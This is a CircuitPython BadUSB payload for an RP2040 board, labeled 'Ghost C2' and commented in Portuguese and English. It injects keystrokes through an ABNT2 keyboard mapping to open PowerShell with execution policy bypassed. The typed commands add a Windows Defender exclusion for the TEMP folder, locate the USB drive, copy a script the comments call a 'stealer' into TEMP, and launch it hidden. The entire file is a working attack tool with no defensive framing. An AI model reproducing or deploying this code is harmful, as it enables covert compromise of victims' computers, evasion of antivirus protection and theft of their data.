# Ghost C2 - BadUSB Stealth Payload (Win+R, sem elevacao / no elevation)
# Rename to code.py before deploying on RP2040

import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode

# Initialize
time.sleep(1)
kbd = Keyboard(usb_hid.devices)
time.sleep(0.5)

# Mapeamento ABNT2 / ABNT2 scancode mapping
ABNT2_SPECIAL = {
    "'":  (0x35, False),    # US grave accent -> ABNT2 apostrophe
    '"':  (0x35, True),     # Shift + US grave -> ABNT2 double quote
    '\\': (0x64, False),    # Non-US backslash (HID 0x64)
    '|':  (0x64, True),     # Shift + Non-US backslash -> pipe
    '/':  (0x87, False),    # International 1 (HID 0x87) -> forward slash
    '?':  (0x87, True),     # Shift + International 1 -> question mark
    ';':  (0x38, False),    # US forward-slash key -> ABNT2 semicolon
    ':':  (0x38, True),     # Shift + US forward-slash -> colon
    '[':  (0x30, False),    # US right-bracket -> open bracket
    ']':  (0x31, False),    # US backslash -> close bracket
    '{':  (0x30, True),     # Shift -> open brace
    '}':  (0x31, True),     # Shift -> close brace
    '~':  (0x34, False),    # US quote -> tilde (dead key)
    '^':  (0x34, True),     # Shift + US quote -> caret (dead key)
    '=':  (0x2E, False),
    '+':  (0x2E, True),
    '-':  (0x2D, False),
    '_':  (0x2D, True),
    '.':  (0x37, False),
    ',':  (0x36, False),
    '<':  (0x36, True),
    '>':  (0x37, True),
}

US_KEYS = {
    'a':Keycode.A,'b':Keycode.B,'c':Keycode.C,'d':Keycode.D,
    'e':Keycode.E,'f':Keycode.F,'g':Keycode.G,'h':Keycode.H,
    'i':Keycode.I,'j':Keycode.J,'k':Keycode.K,'l':Keycode.L,
    'm':Keycode.M,'n':Keycode.N,'o':Keycode.O,'p':Keycode.P,
    'q':Keycode.Q,'r':Keycode.R,'s':Keycode.S,'t':Keycode.T,
    'u':Keycode.U,'v':Keycode.V,'w':Keycode.W,'x':Keycode.X,
    'y':Keycode.Y,'z':Keycode.Z,
    '1':Keycode.ONE,'2':Keycode.TWO,'3':Keycode.THREE,
    '4':Keycode.FOUR,'5':Keycode.FIVE,'6':Keycode.SIX,
    '7':Keycode.SEVEN,'8':Keycode.EIGHT,'9':Keycode.NINE,
    '0':Keycode.ZERO,
    ' ':Keycode.SPACE,
}

US_SHIFT_KEYS = {
    '!': Keycode.ONE, '@': Keycode.TWO, '#': Keycode.THREE,
    '$': Keycode.FOUR, '%': Keycode.FIVE,
    '&': Keycode.SEVEN, '*': Keycode.EIGHT,
    '(': Keycode.NINE, ')': Keycode.ZERO,
}


# Funcoes de digitacao / Typing functions
def type_char(c):
    """Type a single character with ABNT2 mapping."""
    if c in ABNT2_SPECIAL:
        scancode, need_shift = ABNT2_SPECIAL[c]
        if need_shift:
            kbd.press(Keycode.SHIFT)
            time.sleep(0.01)
        report = bytearray(8)
        report[0] = 0x02 if need_shift else 0x00
        report[2] = scancode
        try:
            usb_hid.devices[0].send_report(report)
        except:
            for dev in usb_hid.devices:
                if dev.usage == 6 and dev.usage_page == 1:
                    dev.send_report(report)
                    break
        time.sleep(0.02)
        report[0] = 0x00
        report[2] = 0x00
        try:
            usb_hid.devices[0].send_report(report)
        except:
            for dev in usb_hid.devices:
                if dev.usage == 6 and dev.usage_page == 1:
                    dev.send_report(report)
                    break
        if need_shift:
            kbd.release(Keycode.SHIFT)
        time.sleep(0.02)
        if c in ('~', '^'):
            kbd.press(Keycode.SPACE)
            kbd.release(Keycode.SPACE)
            time.sleep(0.02)
        return

    if c.isupper() and c.lower() in US_KEYS:
        kbd.press(Keycode.SHIFT, US_KEYS[c.lower()])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c in US_KEYS:
        kbd.press(US_KEYS[c])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c in US_SHIFT_KEYS:
        kbd.press(Keycode.SHIFT, US_SHIFT_KEYS[c])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c == '\t':
        kbd.press(Keycode.TAB)
        kbd.release_all()
        time.sleep(0.02)
        return
    if c == '\n':
        kbd.press(Keycode.ENTER)
        kbd.release_all()
        time.sleep(0.02)
        return

def type_string(s, delay=0.03):
    for c in s:
        type_char(c)
        time.sleep(delay)

def press_enter():
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.1)

def press_key(*keys):
    kbd.press(*keys)
    kbd.release_all()
    time.sleep(0.15)


# Execucao do payload stealth / Stealth payload execution

# Win+R -> PowerShell oculto / hidden PowerShell
time.sleep(0.8)
press_key(Keycode.GUI, Keycode.R)
time.sleep(0.6)

type_string("powershell -EP Bypass", delay=0.02)
press_enter()
time.sleep(1.5)

# Exclusao Defender + localiza drive + executa stealer
payload_lines = [
    "try { Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction SilentlyContinue } catch {}",
    "$drv = $null",
    "foreach ($d in 'D','E','F','G','H','I','J','K','L','M','N','O') {",
    "  $p = \"${d}:\\boot.py\"",
    "  if (Test-Path $p) { $drv = $d; break }",
    "}",
    # Resolve python.exe real (alias da Microsoft Store causa problemas)
    "$py = $null",
    "$pp = where.exe python.exe 2>$null",
    "if ($pp) { $py = ($pp | Where-Object { $_ -notlike '*WindowsApps*' } | Select-Object -First 1) }",
    "if (-not $py -and $pp) { $py = $pp | Select-Object -First 1 }",
    "if (-not $py) { $py = 'python.exe' }",
    "if ($drv) {",
    "  $src = \"${drv}:\\s.py\"",
    "  $dst = \"$env:TEMP\\svc.py\"",
    "  Copy-Item $src $dst -Force",
    "  $si = New-Object System.Diagnostics.ProcessStartInfo",
    "  $si.FileName = $py",
    "  $si.Arguments = $dst",
    "  $si.UseShellExecute = $false",
    "  $si.CreateNoWindow = $true",
    "  [System.Diagnostics.Process]::Start($si) | Out-Null",
    "}",
    "exit",
]

for line in payload_lines:
    type_string(line, delay=0.015)
    press_enter()
    time.sleep(0.08)

time.sleep(0.5)
